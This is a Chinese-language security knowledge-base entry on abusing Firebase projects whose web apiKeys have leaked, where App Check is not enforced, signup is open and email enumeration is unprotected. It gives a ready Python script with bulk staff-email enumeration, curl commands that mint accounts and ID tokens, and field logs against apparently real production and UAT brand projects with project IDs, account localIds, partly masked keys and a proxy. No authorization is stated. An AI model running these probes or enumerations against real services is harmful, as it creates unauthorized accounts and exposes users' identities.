# Firebase Identity Toolkit 配置缺陷三连：App Check 未强制 / 自助注册开放 / 邮箱枚举无保护

## 结论一句话
泄露的 Firebase Web apiKey 所属项目如果 **App Check 未强制**，那么 Identity Toolkit 的
signUp / createAuthUri / signInWithPassword 全部可匿名调用，等于把「身份铸造 + 身份库枚举」两件事
零门槛开放。此类配置缺陷本身是 low，但会让后续所有业务侧验证变得可能（能否升级取决于该项目的业务后端是否接受这个 aud 的 token、以及数据面 API 是否启用）。

## 判据总表

| 观察点 | 回显 | 结论 |
|---|---|---|
| `GET /v1/projects?key=$K` | 200 `{projectId, authorizedDomains:[...]}` | apiKey 归属该 projectId；authorizedDomains 决定影响面落在哪个应用 |
| `POST accounts:signUp` + `X-Firebase-AppCheck: garbage` | 200 `idToken` | **App Check 未强制**（本项目缺陷核心） |
| 同上（无 App Check 头） | 200 `idToken` | 身份签发面**根本不要求** App Check，比"头被忽略"更强 |
| 同上（无 App Check 头） | 401 `Firebase App Check token is invalid.` | App Check 强制，需真实 token，另走强制版条目 |
| `POST accounts:signUp` 正常 body | 200 `SignupNewUserResponse` | 自助注册开放，可铸造合法 ID token |
| `POST accounts:signUp` | 400 `ADMIN_ONLY_OPERATION` | 注册关闭 |
| 空 body signUp | 400 `ADMIN_ONLY_OPERATION` | 匿名登录关闭（开着则返回 200） |
| `createAuthUri` 已知存在邮箱 | 200 `registered:true, signinMethods:["password"]` | 未开枚举保护，正例 |
| `createAuthUri` 随机邮箱 | 200 `registered:false` | 正负可分，oracle 成立 |
| `signInWithPassword` 存在 + 错口令 | 400 `INVALID_PASSWORD` | 第二枚举信道（正例） |
| `signInWithPassword` 不存在 + 错口令 | 400 `EMAIL_NOT_FOUND` | 第二枚举信道（负例） |
| 三路全部统一 `INVALID_LOGIN_CREDENTIALS` / 无 registered 字段 | — | 项目已开 Email Enumeration Protection，此路不通（独立配置，不影响注册开放结论） |
| 自铸 token 打 Firestore | 403 `Cloud Firestore API has not been used in project ... or it is disabled` | 数据面未启用，影响止于身份层 |

## 复现脚本（无 App Check token 版）

```python
#!/usr/bin/env python3
# Firebase Identity Toolkit 配置缺陷探测：App Check 是否强制 / 自助注册是否开放 / 邮箱枚举是否被抹平
# 关键点：所有请求统一带 X-Firebase-AppCheck: garbage —— 就是用它来判断"项目到底有没有强制 App Check"
import argparse, json, random, string, sys, time, urllib.error, urllib.request

BASE = "https://identitytoolkit.googleapis.com/v1"
GARBAGE = "garbage"          # 故意用垃圾值：项目未强制时会被忽略

def _call(key, path, body, timeout=25):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(
        f"{BASE}/{path}?key={key}", data=data,
        headers={"Content-Type": "application/json", "X-Firebase-AppCheck": GARBAGE},
        method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

def rnd_email(tag="probe"):
    s = "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(10))
    return f"qa.{tag}.{s}@example.com", "Qa!Str0ng#Tmp9"

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", required=True, help="Firebase web apiKey")
    ap.add_argument("--known", help="已知存在的邮箱（用于正例对照，建议用自建账号）")
    ap.add_argument("--domain", help="待枚举的邮箱域，如 corp-domain.tld")
    ap.add_argument("--candidates", help="候选本地部分文件，一行一个")
    a = ap.parse_args()

    # 1) 归属与影响面
    req = urllib.request.Request(f"{BASE}/projects?key={a.key}")
    with urllib.request.urlopen(req, timeout=25) as r:
        print("[projects]", r.status, r.read().decode())

    # 2) App Check 是否强制（垃圾头 + 自建邮箱注册）
    email, pw = rnd_email("appcheck")
    code, resp = _call(a.key, "accounts:signUp", {"email": email, "password": pw, "returnSecureToken": True})
    print("[signUp+garbage-appcheck]", code, resp[:300])
    if "App Check" in resp:
        print("!! App Check 强制，本脚本不适用；需真实 X-Firebase-AppCheck token", file=sys.stderr)
        return 2
    if "ADMIN_ONLY_OPERATION" in resp:
        print("[-] 自助注册关闭")

    time.sleep(0.8)
    # 3) 匿名登录是否开放（空 body）
    code, resp = _call(a.key, "accounts:signUp", None)
    print("[anon-signUp empty body]", code, resp[:200])

    # 4) 枚举 oracle 正负对照
    if a.known:
        time.sleep(0.8)
        code, resp = _call(a.key, "accounts:createAuthUri",
                            {"identifier": a.known, "continueUri": "http://localhost/"})
        print("[createAuthUri known]", code, resp[:300])
        time.sleep(0.8)
        code, resp = _call(a.key, "accounts:signInWithPassword",
                           {"email": a.known, "password": "NotThePass!0x", "returnSecureToken": True})
        print("[signInWithPassword known]", code, resp[:200])

    neg, _ = rnd_email("nosuch")
    time.sleep(0.8)
    code, resp = _call(a.key, "accounts:createAuthUri",
                       {"identifier": neg, "continueUri": "http://localhost/"})
    print("[createAuthUri random]", code, resp[:300])
    time.sleep(0.8)
    code, resp = _call(a.key, "accounts:signInWithPassword",
                       {"email": neg, "password": "NotThePass!0x", "returnSecureToken": True})
    print("[signInWithPassword random]", code, resp[:200])

    # 5) 批量枚举（只打 createAuthUri，零副作用）
    if a.domain and a.candidates:
        with open(a.candidates, encoding="utf-8") as f:
            for c in (x.strip() for x in f if x.strip()):
                e = c if "@" in c else f"{c}@{a.domain}"
                code, resp = _call(a.key, "accounts:createAuthUri",
                                   {"identifier": e, "continueUri": "http://localhost/"})
                flag = "REGISTERED" if '"registered":true' in resp.replace(" ", "") else "not-found/unknown"
                print(f"[{flag}] {e} HTTP {code}")
                time.sleep(0.8)

if __name__ == "__main__":
    sys.exit(main())
```

## curl 手工复现

```bash
K='<apiKey>'
BASE='https://identitytoolkit.googleapis.com/v1'

# 0) 归属 + 影响面（authorizedDomains 决定这个项目属于哪个应用）
curl -s "$BASE/projects?key=$K"

# 1) App Check 是否强制：垃圾头仍放行 = 未强制
curl -s -X POST "$BASE/accounts:signUp?key=$K" \
  -H 'Content-Type: application/json' \
  -H 'X-Firebase-AppCheck: garbage' \
  --data-binary '{"email":"qa.probe123@example.com","password":"Qa!Str0ng#Tmp9","returnSecureToken":true}'

# 1b) 再跑一轮完全不带 App Check 头 —— 仍 200 说明身份签发面根本不要求
curl -s -X POST "$BASE/accounts:signUp?key=$K" \
  -H 'Content-Type: application/json' \
  --data-binary '{"email":"qa.noac123@example.com","password":"Qa!Str0ng#Tmp9","returnSecureToken":true}'

# 2) 账号是否可持久复用（同 localId 即证明）
curl -s -X POST "$BASE/accounts:signInWithPassword?key=$K" \
  -H 'Content-Type: application/json' \
  --data-binary '{"email":"qa.probe123@example.com","password":"Qa!Str0ng#Tmp9","returnSecureToken":true}'

# 3) 枚举正例
curl -s -X POST "$BASE/accounts:createAuthUri?key=$K" \
  -H 'Content-Type: application/json' -H 'X-Firebase-AppCheck: garbage' \
  --data-binary '{"identifier":"<known-staff>@<corp-domain>","continueUri":"http://localhost/"}'
# -> 200 {"registered":true,"signinMethods":["password"]}

# 4) 枚举负例
curl -s -X POST "$BASE/accounts:createAuthUri?key=$K" \
  -H 'Content-Type: application/json' -H 'X-Firebase-AppCheck: garbage' \
  --data-binary '{"identifier":"qa.nosuch.123456@example.com","continueUri":"http://localhost/"}'
# -> 200 {"registered":false}

# 5) 第二信道
curl -s -X POST "$BASE/accounts:signInWithPassword?key=$K" \
  -H 'Content-Type: application/json' -H 'X-Firebase-AppCheck: garbage' \
  --data-binary '{"email":"<known-staff>@<corp-domain>","password":"NotThePass!0x","returnSecureToken":true}'
# -> 400 INVALID_PASSWORD     （存在）
#   随机邮箱同口令 -> 400 EMAIL_NOT_FOUND（不存在）

# 6) 边界：铸造出的 idToken 能否被业务后端/数据面接受（必做）
curl -s "https://firestore.googleapis.com/v1/projects/<projectId>/databases/(default)/documents/users?pageSize=2&key=$K" \
  -H "Authorization: Bearer <self-minted-idToken>"
# -> 403 "Cloud Firestore API has not been used in project <projectId> before or it is disabled"
curl -s -X POST "https://api.<env>.<corp-domain>/login" \
  -H "Authorization: Bearer <self-minted-idToken>" \
  -H 'Content-Type: application/json' --data-binary '{"type":"staff"}'
# -> 401 {"message":"invalid access token"}；同 IP GET /health -> 200 作阳性对照
```

## 失败时的常见原因

1. **401 `Firebase App Check token is invalid.`** —— 项目强制 App Check。此时垃圾头不生效，必须用真浏览器换 token（另见「App Check 强制版」条目），本条的零门槛路径不成立。
2. **400 `ADMIN_ONLY_OPERATION`** —— 自助注册关闭（`accounts:signUp` 对匿名或 email 均拒）；并非接口不存在。
3. **400 `OPERATION_NOT_ALLOWED` / `PASSWORD_LOGIN_DISABLED`** —— 密码 provider 被关，只剩 federated 身份，`createAuthUri` 的 registered 仍可看但 signinMethods 会是非 password。
4. **三路都统一 `INVALID_LOGIN_CREDENTIALS`、createAuthUri 无 `registered` 字段** —— Email Enumeration Protection 已开启，枚举通道关闭（注册开放结论仍然成立，别把它当成整条失效）。
5. **429 / 大量 QUOTA_EXCEEDED** —— 频率过高，降速到 ≥0.7~2s/请求。
6. **拿到 token 但业务 401 / 数据面 403-404** —— 常见且正常：后端校验 `aud`/projectId 是否为自己信任的项目，或 Firestore/RTDB/Storage 在该项目未启用。跨项目 token 一定不通。
7. **应用面公网 NXDOMAIN** —— `authorizedDomains` 指向的是内部/UAT 域时，可能整套应用面根本不可从公网访问，此时危害只在身份层。

## 影响边界（两条实测形态）
- 案例 A（UAT 项目）：身份层真实成立（可匿名铸造 ID token、可枚举身份库）；业务层未成立（后端 401），应用面 NXDOMAIN。
- 案例 B（生产 + UAT 两个项目）：身份层成立且账号可持久复登；枚举面关闭（Email Enumeration Protection 已开）；数据面全阴性（Firestore 403 未启用、RTDB/Storage 404）；后台域不可解析。
- 因此定级 low：**配置缺陷 + 身份层信息泄露**，不是认证绕过。报告时须同时写清"没拿到什么"，避免夸大。

## 附加实测案例：同技术命中第二组品牌项目（生产 + UAT）

2026-11-10 CST，task#36 / finding_id=643。apiKey 由某后台 test 环境 webpack dev bundle
（`src/utils/firebase/Firebase.js`）内联泄露。

| 项目 | apiKey（脱敏） | authorizedDomains | 结果 |
|---|---|---|---|
| riversedge-live-5c1d8（生产） | `AIzaSyDXR…DhA` | localhost、`*.firebaseapp.com`、`*.web.app` | signUp 200 + idToken |
| riversedge-uat-3c307（UAT） | `AIzaSyAu1…ABg` | 含 `uat.<redacted>` | signUp 200 + idToken |

要点：
1. 带 `X-Firebase-AppCheck: garbage20786` → 200；**完全不带该头** → 同样 200。两轮都跑，后者的说服力更强（说明身份签发面根本不要求 App Check，而不是"头部格式没解析对"）。
2. 铸造出的账号可用 `signInWithPassword` 复登（localId 一致）→ 是可持久使用的合法账号，不是一次性 token。
3. 该组项目 **已开 Email Enumeration Protection**：`createAuthUri` 对所有邮箱只回 sessionId（无 registered 字段），`signInWithPassword` 正负均 400 `INVALID_LOGIN_CREDENTIALS`。与案例 A 相反，说明"注册开放"与"枚举开放"是两个独立配置项，报告里不要混为一谈。
4. 数据面全阴性：Firestore `/v1/projects/<pid>/databases/(default)/documents/users` → 403 "Cloud Firestore API has not been used in project ... or it is disabled"；RTDB `<pid>.firebaseio.com/.json` → 404；Storage → 404。带自铸 Bearer token 也一样。
5. 应用面：生产后台域名因父域 DNS 委派失效不可解析，未取得任何后台/数据访问 → 定级 low，仅身份层。

## 附加实测案例 C（第三组）：skatersz-live / skatersz-uat（Ruby Play Network）

2026-11-10 09:05–09:20 CST，task#36 / finding_id=647，本机 macOS curl 经美国免费代理
`http://3.12.102.40:3128`（中国出口对 Google 全域不可达，代理是既有可用通道）。原始回显落盘
`data/tasks/36/i20819/{signup_live_ac.json,signup_live_noac.json,signup_uat_ac.json,signup_uat_noac.json}`。

| 项目 | projectNumber | apiKey（脱敏） | 结果 |
|---|---|---|---|
| skatersz-live（生产） | 895989073019 | `AIzaSyDIyj…SGIi8` | signUp 200 + idToken ×2（带垃圾头 / 不带头） |
| skatersz-uat（UAT） | 401259432340 | `AIzaSyBALys…pqKtg` | signUp 200 + idToken ×2（带垃圾头 / 不带头） |

1. `GET /v1/projects?key=<live key>` → 200 `{"projectId":"895989073019","authorizedDomains":["localhost","skatersz-live.firebaseapp.com","skatersz-live.web.app","skatersz.<redacted>","play.<redacted-brand>.org","highrollers.<redacted>","sms.highrollers.<redacted>","app.highrollers.<redacted>"]}` —— 该 key 属生产项目且绑多个自有/代管域（影响面比纯 firebaseapp.com 项目更值得跟）。
2. 带 `X-Firebase-AppCheck: garbage20819` → 200 `SignupNewUserResponse` + idToken，localId `3w1McUBb0VWg19IRRBkIkkOJwCx1`。
3. 完全不带 App Check 头、换邮箱再注册 → 仍 200，localId `6gIF1M2MWbgE7EDemijtdTzdAhS2`。两次 localId 不同 ⇒ 可无限铸造。
4. skatersz-uat 同型：带垃圾头 200 localId `DGi6xWXLkGdVeogojXqhBDoBhPi2`；不带头 200 localId `9vOda8kFjChCLEqEz0dKeffNaAV2`。
5. 该项目**未开** Email Enumeration Protection（与案例 B 相反）：
   - `createAuthUri {"identifier":"<known-staff>@<corp-domain>","continueUri":"http://localhost/"}` → 200 `{"registered":true,"signinMethods":["password"]}`；随机 example.com → `{"registered":false}`。
   - `signInWithPassword` 同一 staff 邮箱 + 错口令 → 400 `INVALID_PASSWORD`；随机邮箱同口令 → 400 `EMAIL_NOT_FOUND`。稳定正负分叉，零副作用，未做任何口令喷洒。
6. 边界全阴性（故 low）：Firestore `/v1/projects/skatersz-live/...` → 403 `SERVICE_DISABLED`；RTDB `skatersz-live.firebaseio.com/.json?auth=<idToken>` → 401 `Permission denied`；Storage `/o` → 404；`skatersz-live.web.app` → 404 `Site Not Found`；`skatersz.<redacted>` DoH 查询 NODATA、`highrollers.<redacted>` → REFUSED（lame delegation）。
7. 结论：identitytoolkit 项目仍在签发合法 token，但业务前端/DNS/数据面全下线 → 自铸 token 无消费方。**这类品牌下线的项目仍要登记**：一旦品牌复站、同一 Firebase 项目被复用，该身份面立刻等于后端 Firebase 鉴权层。

## 与既有条目的关系
- 与「App Check 强制版 signInWithPassword oracle」互补：那条的前置是真 token，本条的前置是"项目压根没强制 App Check"。
- 与「Firebase Web apiKey 利用边界清单」一致：apiKey 本身公开，可升级点只有开放注册/开放数据面/管理 API 误配 + 可选枚举面。
- 本条已累计三组品牌项目实测（UAT 单项目 / 生产+UAT 且枚举保护已开 / 生产+UAT 且枚举保护未开），可作为该类配置缺陷的通用判据母本。
